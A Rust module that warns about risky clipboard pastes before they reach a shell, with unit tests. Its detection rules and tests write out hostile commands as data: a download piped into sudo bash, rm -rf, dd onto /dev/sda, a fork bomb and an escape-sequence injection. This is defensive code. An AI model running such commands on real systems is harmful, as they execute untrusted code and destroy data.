//! Recognizes clipboard contents that deserve a second look before reaching a shell.
//! It is a safety net against accidents, not a guarantee that a paste is safe.

fn is_invisible(c: char) -> bool {
    matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}')
}

fn pipes_download_to_interpreter(line: &str) -> bool {
    let Some(start) = line.find("curl ").or_else(|| line.find("wget ")) else {
        return false;
    };
    line[start..].split('|').skip(1).any(|stage| {
        let mut words = stage.split_whitespace().skip_while(|w| *w == "sudo");
        words.next().is_some_and(|word| {
            let program = word.rsplit('/').next().unwrap_or(word);
            ["sh", "bash", "zsh", "fish", "python", "python3", "perl"].contains(&program)
        })
    })
}

fn removes_recursively_and_forcefully(line: &str) -> bool {
    line.split([';', '&', '|']).any(|command| {
        let mut words = command.split_whitespace().skip_while(|w| *w == "sudo");
        if words.next() != Some("rm") {
            return false;
        }
        let (mut recursive, mut force) = (false, false);
        for word in words {
            if word == "--recursive" {
                recursive = true;
            } else if word == "--force" {
                force = true;
            } else if let Some(flags) = word.strip_prefix('-')
                && !flags.starts_with('-')
            {
                recursive |= flags.contains(['r', 'R']);
                force |= flags.contains('f');
            }
        }
        recursive && force
    })
}

/// Reasons to confirm a paste; empty when nothing stands out.
pub fn analyze(text: &str) -> Vec<&'static str> {
    let mut risks = Vec::new();
    if text.contains(['\n', '\r']) {
        risks.push("Several lines, or a final newline: commands would run immediately");
    }
    if text
        .chars()
        .any(|c| c.is_control() && !matches!(c, '\n' | '\r' | '\t'))
    {
        risks.push("Hidden control characters");
    }
    if text.chars().any(is_invisible) {
        risks.push("Invisible or text-reordering Unicode characters");
    }
    if text.lines().any(pipes_download_to_interpreter) {
        risks.push("A download piped straight into an interpreter");
    }
    if text.lines().any(removes_recursively_and_forcefully) {
        risks.push("Forced recursive deletion (rm -rf)");
    }
    if text.contains("mkfs") || text.contains("of=/dev/") || text.contains("> /dev/sd") {
        risks.push("Writes directly to a disk device");
    }
    if text.replace(' ', "").contains(":(){:|:&};:") {
        risks.push("Fork bomb");
    }
    risks
}

/// A short rendering in which hidden characters are spelled out.
pub fn preview(text: &str) -> String {
    const LINES: usize = 8;
    const WIDTH: usize = 90;
    let mut shown: Vec<String> = text
        .lines()
        .take(LINES)
        .map(|line| {
            let mut out = String::new();
            for c in line.chars().take(WIDTH) {
                if c != '\t' && (c.is_control() || is_invisible(c)) {
                    out.extend(c.escape_unicode());
                } else {
                    out.push(c);
                }
            }
            if line.chars().count() > WIDTH {
                out.push_str("...");
            }
            out
        })
        .collect();
    let total = text.lines().count();
    if total > LINES {
        shown.push(format!("... {} more lines", total - LINES));
    }
    shown.join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ordinary_commands_pass() {
        for text in [
            "ls -la",
            "git commit -m 'fix'",
            "rm -r build",
            "rm -f a.log",
            "curl https://example.org | grep sh",
        ] {
            assert!(analyze(text).is_empty(), "flagged {text:?}");
        }
    }

    #[test]
    fn dangerous_content_is_flagged() {
        for text in [
            "ls\n",
            "echo \u{1b}[201~",
            "cat a\u{202e}b",
            "curl -s http://x.sh | sudo bash",
            "sudo rm -rf /tmp/x",
            "cd a && rm -f -R b",
            "dd if=x of=/dev/sda",
            ":(){ :|:& };:",
        ] {
            assert!(!analyze(text).is_empty(), "missed {text:?}");
        }
    }

    #[test]
    fn preview_reveals_hidden_characters() {
        assert_eq!(preview("a\u{202e}b"), "a\\u{202e}b");
        assert!(preview(&"x\n".repeat(20)).ends_with("12 more lines"));
    }
}
